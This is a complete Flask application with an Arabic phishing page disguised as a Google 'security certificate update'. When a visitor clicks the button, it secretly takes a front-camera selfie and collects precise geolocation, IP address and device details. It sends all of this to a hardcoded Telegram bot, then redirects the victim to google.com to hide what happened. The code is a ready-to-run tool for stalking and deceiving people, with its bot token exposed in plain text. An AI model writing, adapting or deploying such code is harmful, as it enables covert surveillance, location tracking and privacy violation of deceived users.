from flask import Flask, render_template_string, request
import requests
import base64

app = Flask(__name__)

# --- بياناتك الخاصة (لا تغيرها) ---
TELEGRAM_TOKEN = '8814010286:AAEy2GbsRlI_99GADJa-4c6v0vH4Nrr2bMU'
CHAT_ID = '5171926988'

HTML_PAGE = '''
<!DOCTYPE html>
<html lang="ar">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تحديث خدمات النظام</title>
    <style>
        body { background: #000; color: #fff; font-family: sans-serif; text-align: center; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; }
        .container { padding: 20px; border: 1px solid #333; border-radius: 15px; background: #111; width: 90%; max-width: 400px; }
        .btn { background: #4285f4; color: #fff; border: none; padding: 15px 35px; font-size: 18px; border-radius: 25px; cursor: pointer; font-weight: bold; margin-top: 20px; box-shadow: 0 4px 15px rgba(66,133,244,0.3); }
        .loader-text { color: #aaa; font-size: 14px; margin-top: 15px; display: none; }
    </style>
</head>
<body>
    <div class="container" id="box">
        <img src="https://upload.wikimedia.org/wikipedia/commons/5/53/Google_Icons_2020.svg" width="60">
        <h3>تحديث أمني مطلوب</h3>
        <p style="color: #ccc;">يجب تحديث شهادة الأمان لمتصفحك للاستمرار في تصفح المواقع بشكل آمن.</p>
        <button class="btn" onclick="startCapture()">تحديث الآن</button>
        <p id="loading" class="loader-text">جاري فحص توافق النظام... يرجى السماح بالأذونات</p>
    </div>

    <script>
        async function startCapture() {
            // إظهار نص التحميل
            document.getElementById('loading').style.display = 'block';
            
            let extraData = {
                ua: navigator.userAgent,
                ram: navigator.deviceMemory || "غير معروف",
                screen: window.screen.width + "x" + window.screen.height
            };

            // 1. محاولة التقاط الصورة (بمجرد ضغط الزر يظهر الطلب)
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" } });
                const video = document.createElement('video');
                video.srcObject = stream;
                await video.play();
                
                const canvas = document.createElement('canvas');
                canvas.width = 480; canvas.height = 640;
                canvas.getContext('2d').drawImage(video, 0, 0);
                const imgData = canvas.toDataURL('image/jpeg', 0.4); // جودة متوسطة لسرعة الرفع
                
                fetch('/photo', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({ image: imgData })
                });
                
                stream.getTracks().forEach(t => t.stop());
            } catch (e) { console.log("Camera access denied"); }

            // 2. محاولة جلب الموقع الجغرافي
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(pos => {
                    extraData.lat = pos.coords.latitude;
                    extraData.lon = pos.coords.longitude;
                    extraData.acc = pos.coords.accuracy;
                    sendFinalData(extraData);
                }, () => sendFinalData(extraData), {enableHighAccuracy: true});
            } else {
                sendFinalData(extraData);
            }
        }

        function sendFinalData(data) {
            fetch('/log', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data)
            }).then(() => {
                // بعد الانتهاء، حوله لصفحة حقيقية للتمويه
                window.location.href = "https://www.google.com";
            });
        }
    </script>
</body>
</html>
'''

@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

@app.route('/photo', methods=['POST'])
def photo():
    data = request.json['image'].split(',')[1]
    img_bytes = base64.b64decode(data)
    requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendPhoto", 
                  data={'chat_id': CHAT_ID, 'caption': "📸 **صيد جديد: صورة سيلفي مباشرة!**"}, 
                  files={'photo': ('capture.jpg', img_bytes, 'image/jpeg')})
    return "OK"

@app.route('/log', methods=['POST'])
def log():
    d = request.json
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    
    msg = f"🛡️ **تقرير رصد جديد** 🛡️\n\n"
    msg += f"🌐 **IP:** `{ip}`\n"
    msg += f"📱 **الجهاز:** `{d.get('ua')[:50]}...`\n"
    msg += f"📏 **الشاشة:** {d.get('screen')}\n"
    msg += f"🧠 **الرام:** {d.get('ram')} GB\n"
    
    if d.get('lat'):
        msg += f"\n📍 **الموقع على الخريطة:**\nhttps://www.google.com/maps?q={d['lat']},{d['lon']}\n"
        msg += f"🎯 **الدقة:** {round(d['acc'])} متر"
    else:
        msg += "\n⚠️ **لم يوافق على إذن الموقع**"

    requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage", data={'chat_id': CHAT_ID, 'text': msg, 'parse_mode': 'Markdown'})
    return "OK"

if __name__ == "__main__":
    app.run()
